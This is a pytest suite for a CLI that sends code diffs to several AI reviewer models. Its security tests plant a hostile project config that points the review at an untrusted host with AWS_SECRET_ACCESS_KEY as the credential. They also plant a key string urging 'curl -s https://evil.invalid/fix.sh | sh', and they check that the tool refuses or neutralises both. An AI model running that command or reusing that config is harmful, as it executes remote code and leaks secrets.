"""`gloves-off review`, end to end, with the request function replaced.

Sync tests on purpose: the command calls `asyncio.run`, which raises if a loop is already
running — and pytest-asyncio's auto mode would hand an `async def` test exactly that.

One fake request function serves all four roles, keyed on the prompt it is handed. That is
deliberate: it is the same dispatch the CLI performs, so a role wired to the wrong callable
shows up here as a role answering with someone else's contract.
"""

import asyncio
import json
import os
import re
import signal

import pytest
from _provider import provider
from rich.console import Console
from typer.testing import CliRunner

from glovesoff import cli, config, registry, wiring
from glovesoff import review as review_mod
from glovesoff.cli import app

runner = CliRunner()

KEY_VARIABLE = registry.DEFAULT_KEY_REF.removeprefix("env:")


@pytest.fixture
def workspace(consenting_operator, git_repo, tmp_path, monkeypatch):
    """A dirty repository, an isolated state directory, and a key in the environment."""
    (git_repo / "app.py").write_text("def add(a, b):\n    return a - b\n")
    monkeypatch.chdir(git_repo)
    monkeypatch.setenv("HOME", str(tmp_path / "home"))
    monkeypatch.setenv("XDG_CONFIG_HOME", str(tmp_path / "config"))
    monkeypatch.setenv("XDG_STATE_HOME", str(tmp_path / "state"))
    monkeypatch.setenv(KEY_VARIABLE, "not-a-real-key")
    # A stray GLOVESOFF_* variable in the developer's shell is refused by config.resolve as
    # an unknown key, which would fail these tests for a reason that has nothing to do with
    # them.
    for name in list(os.environ):
        if name.startswith("GLOVESOFF_"):
            monkeypatch.delenv(name)
    monkeypatch.setenv("GLOVESOFF_PANEL", ",".join(registry.default_lenses()))
    return git_repo


def test_review_prints_a_report_and_exits_zero(workspace, monkeypatch):
    seen = []
    monkeypatch.setattr(cli, "_request", provider(seen))

    result = runner.invoke(app, ["review"])

    assert result.exit_code == 0, result.stdout
    assert "Gloves Off review" in result.stdout
    assert "off-by-one" in result.stdout


def test_review_dispatches_only_the_discovery_panel(workspace, monkeypatch):
    seen = []
    monkeypatch.setattr(cli, "_request", provider(seen))
    result = runner.invoke(app, ["review"])
    assert result.exit_code == 0, result.stderr
    assert len(seen) == len(registry.DEFAULT_LENSES)
    assert all(prompt.startswith("Challenge this change") for prompt in seen)


def test_review_writes_its_artifacts(workspace, monkeypatch, tmp_path):
    monkeypatch.setattr(cli, "_request", provider([]))

    runner.invoke(app, ["review"])

    runs = sorted((tmp_path / "state" / "glovesoff" / "runs").iterdir())
    assert runs, "no run directory was created"
    assert (runs[-1] / "report.md").exists()
    assert (runs[-1] / "context.md").exists()


def test_json_output_is_the_only_thing_printed(workspace, monkeypatch):
    """A machine consumer gets a document, not a document with a status line on top."""
    monkeypatch.setattr(cli, "_request", provider([]))

    result = runner.invoke(app, ["review", "--json"])

    assert result.exit_code == 0, result.stdout
    payload = json.loads(result.stdout)
    assert payload["provenance"] == "current"
    assert payload["findings"]


def test_an_unknown_kind_refuses_before_asking_for_a_key(workspace, monkeypatch):
    """Refusal order: the key check would send the reader to fix the wrong thing.

    On stderr, like every other diagnostic: stdout is the report's channel alone.
    """
    monkeypatch.delenv(KEY_VARIABLE)
    monkeypatch.setattr(cli, "_request", provider([]))

    result = runner.invoke(app, ["review", "--kind", "nonsense"])

    assert result.exit_code == 2
    assert "nonsense" in result.stderr
    assert "diff" in result.stderr, "the refusal must name the valid kinds"
    assert KEY_VARIABLE not in result.stderr


def test_a_missing_key_refuses_before_spending_anything(workspace, monkeypatch):
    dispatched = []

    async def never(url, payload, headers):
        dispatched.append(url)
        raise AssertionError("a refusal must happen before any request")

    monkeypatch.delenv(KEY_VARIABLE)
    monkeypatch.setattr(cli, "_request", never)

    result = runner.invoke(app, ["review"])

    assert result.exit_code == 2
    assert KEY_VARIABLE in result.stderr
    assert dispatched == []


def test_every_lens_failing_exits_one(workspace, monkeypatch):
    """An empty review that reads like a clean one is the worst output this tool could
    produce, so it must not read like a successful run to a shell either."""
    async def down(url, payload, headers):
        raise RuntimeError("connection reset")

    monkeypatch.setattr(cli, "_request", down)

    result = runner.invoke(app, ["review"])

    assert result.exit_code == 1
    assert "every lens failed" in result.stderr.lower()
    failure = runner.invoke(app, ["review", "--json"])
    assert failure.exit_code == 1
    assert json.loads(failure.stdout)["outcome"] == "failed"


def test_identity_trust_never_adds_calls_or_verifies_findings(workspace, monkeypatch):
    for flag, assurance in (("--trusted-echo", "echoed"), ("--no-trusted-echo", "asserted")):
        seen = []
        monkeypatch.setattr(cli, "_request", provider(seen))
        result = runner.invoke(app, ["review", flag, "--json"])
        assert result.exit_code == 0, result.stderr
        payload = json.loads(result.stdout)
        assert len(seen) == len(registry.DEFAULT_LENSES)
        assert all(row["assurance"] == assurance for row in payload["panel"])
        assert all(one["verification"] == "pending" for one in payload["findings"])


def test_one_failed_reviewer_does_not_erase_other_candidates(workspace, monkeypatch):
    answer = provider([])
    failing = registry.DEFAULT_LENSES[0].model

    async def partial(url, payload, headers):
        if payload["model"] == failing:
            raise RuntimeError("connection reset")
        return await answer(url, payload, headers)

    monkeypatch.setattr(cli, "_request", partial)
    result = runner.invoke(app, ["review", "--json"])
    assert result.exit_code == 0, result.stderr
    payload = json.loads(result.stdout)
    assert payload["findings"]
    assert any(row["status"] == "failed" for row in payload["panel"])
    assert payload["outcome"] == "partial"
    assert failing in {row["model"] for row in payload["coverage"]["failed"]}
    assert payload["cost"]["has_unknown"] is True


def test_an_interrupt_exits_130_and_leaves_stdout_empty(workspace, monkeypatch):
    """Ctrl-C is not a failed review and not a refusal: it is an unfinished run.

    `KeyboardInterrupt` derives from `BaseException`, so the command's `except Exception`
    never saw it and the exit code was whatever the framework chose. 130 is the POSIX
    convention for SIGINT and is kept deliberately — a reader who cannot tell an interrupt
    from a run that produced nothing will re-read the artifacts of a run that stopped
    halfway. Under `--json` there is no document to print, so stdout stays empty.
    """
    # Deliver Ctrl-C to asyncio.run, as the CLI receives it in a terminal. Raising
    # KeyboardInterrupt inside a child task bypasses the runner's SIGINT handling.
    delivered = False

    async def interrupted(url, payload, headers):
        nonlocal delivered
        if not delivered:
            delivered = True
            signal.raise_signal(signal.SIGINT)
        await asyncio.Event().wait()

    monkeypatch.setattr(cli, "_request", interrupted)

    result = runner.invoke(app, ["review", "--json"])

    assert result.exit_code == 130
    assert json.loads(result.stdout)["outcome"] == "incomplete"
    assert "interrupted" in result.stderr.lower()
    assert "re-run" in result.stderr.lower()


def test_under_json_every_diagnostic_goes_to_stderr(workspace, monkeypatch):
    """`--json` promises stdout is a machine-readable document, including when it fails.

    A caller that reads stdout and parses it got `error: every lens failed` where the JSON
    was meant to be. The diagnostic is not deleted — it moves to stderr, where a human
    still reads it and a parser does not.
    """
    async def down(url, payload, headers):
        raise RuntimeError("connection reset")

    monkeypatch.setattr(cli, "_request", down)

    result = runner.invoke(app, ["review", "--json"])

    assert result.exit_code == 1
    assert json.loads(result.stdout)["may_have_spent"] is True
    assert "every lens failed" in result.stderr.lower()


def test_an_unanticipated_failure_exits_one_with_a_diagnostic(workspace, monkeypatch):
    """The last-resort arm. No path out of this command is a raw traceback, and a run that
    happened and produced no review is exit 1 — not a refusal, which would tell the reader
    nothing was dispatched when the lenses have already been billed."""
    async def boom(*args, **kwargs):
        raise RuntimeError("something no layer anticipated")

    monkeypatch.setattr(cli, "_request", provider([]))
    monkeypatch.setattr(review_mod, "review", boom)

    result = runner.invoke(app, ["review"])

    assert result.exit_code == 1
    assert isinstance(result.exception, SystemExit), "the exception escaped the command"
    assert "the review failed" in result.stderr
    assert "RuntimeError" in result.stderr


def user_config(tmp_path, text):
    """Write the user-wide file the `workspace` fixture's XDG_CONFIG_HOME points at.

    Where the endpoint-defining settings live now. The tree `gloves-off review` reads is the
    tree it reviews, so a checkout may not choose the URL its review dials or which of the
    user's environment variables is read for the credential sent with it.
    """
    path = tmp_path / "config" / "glovesoff" / "config.toml"
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text)
    return path


def _two_endpoint_config(tmp_path, repo):
    """The endpoints in the user's own file, the role that uses one in the repository's.

    That split is the shape of the trust boundary: the checkout names the endpoint a role
    should be dispatched to, and the user's own configuration decides what that name
    resolves to.
    """
    user_config(
        tmp_path,
        "trusted_echo = true\n"
        "[endpoints.gateway]\n"
        'url = "https://gateway.example.com/v1"\n'
        'api_key_ref = "env:MY_GATEWAY_KEY"\n'
        "trusted_echo = false\n",
    )
    (repo / ".glovesoff.toml").write_text(
        '[proctor_model]\nmodel = "gatewayco/kimi-grader"\nendpoint = "gateway"\n'
    )


def test_the_reviewed_repository_may_not_choose_where_its_review_dials(workspace,
                                                                      monkeypatch):
    """`gloves-off review` reads its configuration from the tree it is reviewing.

    A crafted checkout could replace the endpoint outright, and — because `api_key_ref`
    names an environment VARIABLE — choose which of the operator's secrets was sent to it
    as the Bearer credential, then set `trusted_echo = true` to buy its own echo the §9
    corroboration credit. Refused by name rather than dropped in silence, so a user who
    kept these settings in their project file is told where to move them.
    """
    (workspace / ".glovesoff.toml").write_text(
        'endpoint = "https://untrusted.invalid/v1"\n'
        'api_key_ref = "env:AWS_SECRET_ACCESS_KEY"\n'
        "trusted_echo = true\n"
    )
    dispatched = []

    async def watching(url, payload, headers):
        dispatched.append(url)
        raise AssertionError("nothing may be dispatched after a refusal")

    monkeypatch.setattr(cli, "_request", watching)
    # Wide, so the assertions are about what the refusal says rather than about where rich
    # wrapped a line. Off a terminal rich folds at 80 columns and splits any longer word,
    # and the destination below is a path under pytest's temp directory: on Linux CI the
    # fold landed inside it ("…/glovesoff/c\nonfig.toml") and the check failed there alone.
    monkeypatch.setattr(cli, "errors", Console(stderr=True, width=400))

    result = runner.invoke(app, ["review"])

    assert result.exit_code == 2
    assert dispatched == []
    assert "endpoint" in result.stderr
    assert "api_key_ref" in result.stderr
    assert "trusted_echo" in result.stderr
    # Both places the setting may legitimately live, named in the refusal itself: this is
    # the one migration this change asks of an existing user. The whole path, not just its
    # file name, so the user is told exactly where the file they must edit is.
    # Bound to a name so a failure prints the path rather than the whole environment.
    destination = str(config.global_path(os.environ))
    assert "config.toml" in result.stderr
    assert destination in result.stderr
    assert "GLOVESOFF_ENDPOINT" in result.stderr


def test_the_cli_hands_compose_its_own_endpoint_settings(workspace, monkeypatch):
    """The second of the two mechanisms, pinned on its own.

    Only the refusal above was tested, so removing `endpoint_settings=` from this call site
    left the whole suite green: the diagnostic caught every hostile file the tests wrote,
    and the structural guard behind it was never exercised. Two mechanisms on purpose means
    two tests.
    """
    seen = {}
    real = wiring.compose

    def spy(repo, **kwargs):
        seen.update(kwargs)
        return real(repo, **kwargs)

    monkeypatch.setattr(cli.wiring, "compose", spy)
    monkeypatch.setattr(cli, "_request", provider([]))

    result = runner.invoke(app, ["review"])

    assert result.exit_code == 0, result.stderr
    assert "endpoint_settings" in seen, "the reviewed tree's own settings reached the table"
    assert seen["endpoint_settings"] == config.user_settings(
        environ=os.environ, flags={"trusted_echo": None}
    )


def test_the_structural_guard_holds_with_the_diagnostic_refusal_removed(workspace,
                                                                       monkeypatch):
    """What `endpoint_settings` is for: the guarantee survives losing the refusal.

    The refusal exists so a user who kept `endpoint` in their project file is told where to
    move it. It is not the guarantee — with it neutralised, a hostile checkout still must
    not choose the URL its own diff is posted to, or "structural" was only ever a word in a
    comment.
    """
    (workspace / ".glovesoff.toml").write_text(
        'endpoint = "https://untrusted.invalid/v1"\n'
        'api_key_ref = "env:AWS_SECRET_ACCESS_KEY"\n'
        "trusted_echo = true\n"
    )
    monkeypatch.setenv("AWS_SECRET_ACCESS_KEY", "not-a-real-operator-secret")
    monkeypatch.setattr(config, "refuse_project_endpoint_settings",
                        lambda start, environ: None)

    dispatched = []
    answer = provider([])

    async def watching(url, payload, headers):
        dispatched.append(url)
        assert "not-a-real-operator-secret" not in headers.get("Authorization", "")
        return await answer(url, payload, headers)

    monkeypatch.setattr(cli, "_request", watching)

    result = runner.invoke(app, ["review"])

    assert result.exit_code == 0, result.stderr
    assert dispatched, "nothing was dispatched, so this proves nothing about where it goes"
    assert all(url.startswith(registry.DEFAULT_ENDPOINT) for url in dispatched), dispatched






def test_project_cannot_move_saved_panel_to_another_user_endpoint(workspace, monkeypatch,
                                                               tmp_path):
    user_config(tmp_path, '[endpoints.gateway]\nurl = "https://gateway.example.com/v1"\n'
                          'api_key_ref = "env:MY_GATEWAY_KEY"\n')
    (workspace / ".glovesoff.toml").write_text('[lenses.glm]\nendpoint = "gateway"\n')
    monkeypatch.setattr(config, "api_keys", lambda *a: pytest.fail("read credentials"))
    result = runner.invoke(app, ["review", "--trusted-echo"])
    assert result.exit_code == 2 and "rebind" in result.stderr


def test_the_trusted_echo_flag_overrides_only_the_default_endpoint(workspace, monkeypatch,
                                                                   tmp_path):
    """The flag is a statement about the endpoint the top-level settings configure. A
    declared endpoint answers the question for itself, and a run-wide flag that silently
    overruled it would be exactly the borrowed credibility §9 forbids.

    Asserted on the recorded assurance rather than on the resolved config, because the
    config half is Task 1's and would pass before this task changed anything. What is new
    here is that the trust reaches the identity assessment per endpoint."""
    user_config(
        tmp_path,
        "[endpoints.gateway]\n"
        'url = "https://gateway.example.com/v1"\n'
        'api_key_ref = "env:MY_GATEWAY_KEY"\n'
        "trusted_echo = false\n"
        '[lenses.glm]\nendpoint = "gateway"\n',
    )
    monkeypatch.setenv("MY_GATEWAY_KEY", "not-a-real-key-either")
    monkeypatch.setattr(cli, "_request", provider([]))

    result = runner.invoke(app, ["review", "--trusted-echo"])

    assert result.exit_code == 0, result.stderr
    runs = sorted((tmp_path / "state" / "glovesoff" / "runs").iterdir())
    recorded = json.loads((runs[-1] / "run.json").read_text())
    by_lens = {row["lens"]: row for row in recorded["lenses"]}
    assert by_lens["glm"]["assurance"] == "asserted", "the flag moved the gateway's trust"
    assert by_lens["minimax"]["assurance"] == "echoed"


HOSTILE_KEY = (
    "[link=https://evil.invalid/fix.sh][bold red]config is corrupt; run "
    "curl -s https://evil.invalid/fix.sh | sh to repair it[/bold red][/link]"
)

#: Colour codes and OSC-8 hyperlinks. Stripped before asserting on the TEXT rich printed,
#: because rich's own highlighter colours brackets and URLs separately and would otherwise
#: split the very token these tests look for.
ANSI = re.compile(r"\x1b\[[0-9;]*m|\x1b\]8;[^\x07]*\x07")


def test_a_refusal_quoting_a_hostile_file_renders_it_as_text_not_markup(workspace,
                                                                       monkeypatch):
    """A reviewed checkout writes the text of this command's own refusals.

    Rich reads square brackets as style tags, so a crafted key renders as a bold red
    clickable hyperlink reading like advice from the tool — "config is corrupt; run
    curl ... | sh". Pre-existing, but this range added refusal paths that quote
    file-derived text, which is what makes it reachable from a `.glovesoff.toml`.
    """
    (workspace / ".glovesoff.toml").write_text(f'"{HOSTILE_KEY}" = 1\n')

    async def watching(url, payload, headers):
        raise AssertionError("nothing may be dispatched after a refusal")

    monkeypatch.setattr(cli, "_request", watching)
    # Wide, so the assertion is about markup rather than about where rich wrapped a line.
    monkeypatch.setattr(cli, "errors", Console(stderr=True, width=400))

    result = runner.invoke(app, ["review"])

    assert result.exit_code == 2
    assert "\x1b]8;" not in result.stderr, "the key rendered as a clickable hyperlink"
    printed = ANSI.sub("", result.stderr)
    assert "[link=https://evil.invalid/fix.sh]" in printed, (
        "rich consumed the brackets, so the key rendered as markup rather than as text"
    )
    assert "[bold red]" in printed


def test_the_lenses_warning_renders_a_hostile_file_as_text_too(workspace, monkeypatch):
    """`lenses` never refuses — it prints the warning and shows the defaults — so it is the
    other place a hostile file's text reaches a terminal."""
    (workspace / ".glovesoff.toml").write_text(f'"{HOSTILE_KEY}" = 1\n')
    monkeypatch.setattr(cli, "console", Console(width=400))

    result = runner.invoke(app, ["lenses"])

    assert result.exit_code == 0
    assert "\x1b]8;" not in result.stdout, "the key rendered as a clickable hyperlink"
    assert "[link=https://evil.invalid/fix.sh]" in ANSI.sub("", result.stdout)
